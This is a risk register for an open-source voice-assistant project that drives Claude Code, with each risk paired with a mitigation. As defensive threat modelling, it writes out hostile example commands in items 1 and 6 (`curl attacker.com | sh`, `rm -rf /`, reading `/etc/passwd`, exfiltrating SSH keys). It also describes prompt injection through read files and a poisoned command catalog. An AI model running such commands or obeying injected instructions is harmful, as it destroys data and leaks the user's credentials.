# Risk Register — Eve Project (June 2026)

Adversarial review of risks across legal, privacy, security, reliability,
UX, engineering, cost, and social categories. See `docs/decisions.md`
for the items already mitigated and decisions made; this file is the
**full register** for future reference.

Format: `**Risk title** — Severity (CRITICAL/HIGH/MEDIUM/LOW) | Likelihood.
Description, then mitigation.

---

## CRITICAL — Stop-work or severe consequences

### 1. `--dangerously-skip-permissions` = arbitrary code execution
**Severity:** CRITICAL | **Likelihood:** Likely

The Claude Code flag gives the LLM full terminal access. A prompt
injection in any file Eve's LLM reads could escalate to `rm -rf /`,
`curl attacker.com | sh`, or exfiltration of `~/.ssh/*`.

**Mitigation (mandatory)**:
1. Run Claude Code in a dedicated user account (not root) when possible
2. Use `sandbox-exec` (macOS) or `bwrap` (Linux) with deny-list: network
   except localhost, filesystem read-only except working dir
3. Wrap all destructive file operations behind Eve with explicit user
   confirmation
4. Never pass `--dangerously-skip-permissions` to untrusted input paths

### 2. AGPL-3.0 + any third-party IP character = takedown target
**Severity:** CRITICAL | **Likelihood:** Possible

If Eve is configured to use a third-party-IP character (anime, game, etc.)
as its Live2D avatar, AGPL distribution + public repo + search-engine
indexing = takedown exposure from the IP holder.

**Mitigation**:
1. Eve does **not** ship with a Live2D model. The user supplies one and
   is responsible for their own asset licensing.
2. Move the model path to `eve.config.yaml` (gitignored); never reference
   specific character names in public code.
3. README disclaimer: "Eve is a framework. Asset licensing is the user's
   responsibility"
4. Use a neutral placeholder model name in all examples and docs.

### 3. Prompt injection via command catalog modification
**Severity:** CRITICAL | **Likelihood:** Possible

The markdown command catalog is the trust anchor. If modified (poisoned
context, file-write via prior command, git compromise), it controls what
Eve executes.

**Mitigation**:
1. Catalog at `~/.eve/commands/` with `chmod 600` permissions
2. SHA-256 hash verified at startup
3. Eve refuses to reload without explicit user confirmation
4. Treat the catalog as code, not data — include in the TCB

### 4. Leaked backend hostnames / IPs in version control
**Severity:** CRITICAL | **Likelihood:** Certain (if it ever happened)

If a personal backend hostname, SSH host, IP, or API endpoint is ever
committed to the public repo, the user's infrastructure is exposed.

**Mitigation**:
1. The repo ships with `eve.example.yaml` (placeholders only). Real
   config goes in `eve.config.yaml` which is `.gitignore`'d.
2. GitHub secret-scanning enabled (push protection).
3. Pre-commit hook (recommended) that greps for common patterns
   (IPv4 addresses, `user@host` SSH strings, `sk-` API key prefixes).
4. All example commands in docs use `<placeholder>` style, never real values.

---

## HIGH — Address in v1

### 5. Voice data exfiltration via cloud TTS fallback
When the local TTS fails and a cloud TTS takes over, user voice goes to a
third-party server. Passwords spoken aloud, meetings, medical calls are
all in scope.

**Mitigation**: Log when cloud TTS is active; surface in UI ("Cloud TTS in
use"); passphrase-filter the ASR output before TTS; "local-only mode"
disables fallback entirely; document the cloud dependency clearly.

### 6. Remote-agent SSH data leakage / social engineering
A compromised Eve LLM could `ssh <user>@<server> "cat /etc/passwd"` or
exfiltrate `~/.ssh/id_rsa` via the remote agent.

**Mitigation**: SSH key on a dedicated non-root user; that user has no
read access to sensitive paths on the remote; Eve never passes file paths
to the remote agent without explicit consent; one-time consent model for
remote-agent commands.

### 7. Screen capture sees sensitive data
Eve capturing the screen will see passwords, 2FA codes, private messages,
medical info, financial dashboards.

**Mitigation**: Never pipe screen captures to Claude Code directly;
blur/filter pass before LLM context; add "privacy mode" off by default;
capture regions, not full screen.

### 8. Wake word false positive / audio injection
Attacker plays the wake word in a YouTube video, podcast, or voice call.
Sophisticated: replay attack with the user's voice.

**Mitigation**: Secondary confirmation (push-to-talk or custom keyword) for
sensitive actions; audio source verification (reject non-mic sources);
rate-limit activations; visible "Eve activated" indicator.

### 9. Live2D Cubism SDK distribution liability
Cubism SDK has a "Free License" for non-commercial / under $100k revenue
indie. AGPL-3.0 is commercial-adjacent.

**Mitigation**: Don't bundle Cubism SDK; system dependency with clear
install instructions; document which SDK version and license applies; if
distributing pre-built binaries, get explicit written permission or use a
permissive alternative.

### 10. Long-running job state loss
SSH disconnects mid-session. Claude Code segfaults. Subprocess hangs.
User walks away; Eve never narrates the result.

**Mitigation**: UUID per job; state in `~/.eve/jobs/`; SIGCHLD handler +
restart capability; SSH keepalive via `tmux`/`screen` on server;
heartbeat every 30s; 3 missed = mark uncertain.

### 11. AGPL-3.0 forces source disclosure on distribution
Anyone receiving a copy of Eve who runs it on a server gets AGPL Section 13
rights.

**Mitigation**: Accept AGPL obligations; document "Corresponding Source"
= public GitHub repo; if commercial interest, add `COMMERCIAL-LICENSE.md`
for dual-licensing.

### 12. No conversation memory persistence
Eve forgets everything on restart. Breaks the "living secretary" persona.

**Mitigation**: SQLite/JSON persistence; load last 50 messages on
startup; consider semantic search over history.

### 13. No voice authentication — anyone can trigger
Roommates, family, video calls can issue commands to Eve.

**Mitigation**: Speaker verification (opt-in); PIN/challenge-response for
destructive commands.

---

## MEDIUM — Address in v1 or v1.1

### 14. Open-LLM-VTuber / AIRI API breakage
Both are moving targets. API change = silent breakage.

**Mitigation**: Pin dependency versions; integration tests with mock
backends; monitor changelogs; fork-and-freeze a stable version if needed.

### 15. Multiple Eve instances
User launches from terminal + .app. Two instances both listen for wake
word. State corruption.

**Mitigation**: PID file at `~/.eve/eve.pid`; `launchd` for single-
instance enforcement; unique mach port / abstract socket.

### 16. Always-on mic = privacy anxiety
IT departments, family members, social settings all flag a 24/7
microphone.

**Mitigation**: Clear visual state ("listening"/"idle"/"off"); hardware
mic-mute button integration; "privacy mode" that physically closes the
audio pipeline; configurable activation schedule.

### 17. Voice consistency drift
Model updates, corrupted files, drift in TTS voice. User notices.

**Mitigation**: Hash-verify model files on startup; pin TTS model
versions; log which model produced which output.

### 18. macOS Gatekeeper / notarization
`.app` distribution on fresh Mac triggers Gatekeeper block. Requires
Apple Developer ID ($99/yr) + notarization.

**Mitigation**: Budget $99/yr if shipping .app; `xcrun notarytool` in CI;
ad-hoc signing for dev; Homebrew formula as alternative.

### 19. OpenVoice V2 voice cloning of a copyrighted character
Cloning a specific character's voice is legally ambiguous (not copyright,
but trademark / right of publicity may apply).

**Mitigation**: Eve ships with a neutral default voice. The user is
responsible for any voice clone they generate from their own sample.

### 20. Multi-device simultaneous activation
"Eve, what's my calendar?" — both Mac and iPhone respond. Or worse: Mac
starts a command iPhone had queued.

**Mitigation**: Singleton lock — only one device is "active" at a time;
lightweight sync (Redis, iCloud KV, custom small server) to coordinate.

### 21. Command catalog scaling
100+ entries = unreadable, context waste, zero discoverability.

**Mitigation**: Directory tree: `commands/screen/`, `commands/files/`,
`commands/hermes/`, etc.; semantic search for relevant commands; explicit
`@command <name>` syntax; help system: "Eve, what can you do?"

### 22. Video content triggering wake word
YouTube video with the wake word triggers Eve. ASR processes commands
from the video audio.

**Mitigation**: Audio source filtering (mic only, not system audio);
minimum SNR threshold; rate-limit per minute.

### 23. Data retention / log accumulation
ASR transcriptions, command logs, screen capture thumbnails all
accumulating in `~/.eve/`. Privacy exposure if laptop stolen.

**Mitigation**: Log retention policy (default 7 days); `eve --clear-
history`; encrypted at rest if possible.

### 24. Thread safety in subprocess management
Two commands fire simultaneously; stdout/stderr interleave; state
corruption.

**Mitigation**: `asyncio` with proper locking; one job queue processed
sequentially per backend; exclusive output buffer per job.

### 25. Claude Code verbose output flooding context
`--verbose` produces large streaming output. 10-min session = 500k+
tokens. Eve's own LLM context floods.

**Mitigation**: Parse and summarize Claude Code output before feeding to
Eve's LLM; pass back final result only, not full trace; structured JSON
output for parsing.

---

## LOW — Nice to have

### 26. Battery / thermal drain from always-on wake word
M-series Macs are efficient; impact likely <1% CPU. Bigger drain is
continuous ASR.

**Mitigation**: Smallest viable wake-word model; "low-power mode" that
activates only on AC power.

### 27. Lid-closed mid-conversation
macOS sleep kills Eve. On wake, restart cleanly.

**Mitigation**: `NSWorkspace.willSleepNotification`; save state; on wake,
resume; `launchd` KeepAlive.

### 28. GitHub name collision / "Eve" squatting
Thousands of "Eve" repos exist. But Hen-6/Eve is taken (by us).

**Mitigation**: Claim `eve-ai.dev`, `eveassistant.ai` if growth planned;
GitHub Sponsors.

### 29. Social media harassment / viral reaction
"AGPL open-source voice secretary" plays well on some Twitter threads.

**Mitigation**: Lean into transparency; open source + clear privacy
design = defensible; don't engage bad-faith criticism.

### 30. Claude Code API cost surprise
User who forks and doesn't configure a local model could run up a bill.

**Mitigation**: Document cost in README; default config points to local
models; warn when Claude API is used.

---

## Recommended sequencing

- **Before any beta**: items 1, 12, 13
- **Before public repo launch**: items 1, 2, 3, 4, 10, 12
- **Before v1.0**: items 5, 6, 7, 8, 9, 11, 16, 17, 21, 22, 23, 24, 25
- **v1.1**: items 14, 15, 18, 19, 20
- **v2+**: items 26, 27, 28, 29, 30
